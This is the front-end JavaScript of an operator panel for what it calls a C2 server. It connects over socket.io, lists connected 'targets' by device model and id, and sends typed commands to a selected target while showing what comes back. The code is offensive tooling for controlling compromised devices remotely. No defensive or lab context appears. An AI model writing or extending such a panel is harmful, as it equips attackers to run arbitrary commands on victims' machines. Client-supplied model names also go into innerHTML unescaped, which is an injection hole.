const socket = io();
let currentTarget = null;
let clients = {};

const clientsList = document.getElementById('clients-list');
const activeTarget = document.getElementById('active-target');
const statusDot = document.getElementById('status-dot');
const terminal = document.getElementById('terminal');
const input = document.getElementById('cmd-input');

function log(text, type = 'sys') {
    const div = document.createElement('div');
    div.className = type + '-msg';
    div.innerText = text;
    terminal.appendChild(div);
    terminal.scrollTop = terminal.scrollHeight;
}

socket.on('connect', () => log('Connected to C2 server...'));

socket.on('client_new', (data) => {
    clients[data.id] = { model: 'Connecting...' };
    renderClients();
});

socket.on('client_update', (data) => {
    if (clients[data.id]) clients[data.id].model = data.model;
    renderClients();
});

socket.on('client_gone', (data) => {
    delete clients[data.id];
    if (currentTarget === data.id) {
        currentTarget = null;
        activeTarget.innerText = 'No Target Selected';
        statusDot.classList.remove('online');
    }
    renderClients();
    log(`Target disconnected: ${data.id}`, 'err');
});

socket.on('client_out', (data) => {
    if (data.id !== currentTarget) return;
    if (data.type === 'SENT') log(`> ${data.text}`, 'cmd');
    else if (data.type === 'ERR') log(data.text, 'err');
    else log(`[${data.type}]\n${data.text}`);
});

function renderClients() {
    clientsList.innerHTML = '';
    Object.keys(clients).forEach(id => {
        const div = document.createElement('div');
        div.className = 'client-item' + (id === currentTarget ? ' active' : '');
        div.innerHTML = `<div class="client-model">${clients[id].model}</div><div class="client-ip">${id}</div>`;
        div.onclick = () => selectClient(id);
        clientsList.appendChild(div);
    });
}

function selectClient(id) {
    currentTarget = id;
    activeTarget.innerText = clients[id].model;
    statusDot.classList.add('online');
    renderClients();
    log(`Target selected: ${id}`, 'cmd');
}

function sendCmd(cmd) {
    if (!currentTarget) return log('Select a target first!', 'err');
    socket.emit('send_cmd', { id: currentTarget, cmd });
}

function sendManual() {
    if (!input.value) return;
    sendCmd(input.value);
    input.value = '';
}

input.addEventListener('keypress', (e) => { if (e.key === 'Enter') sendManual(); });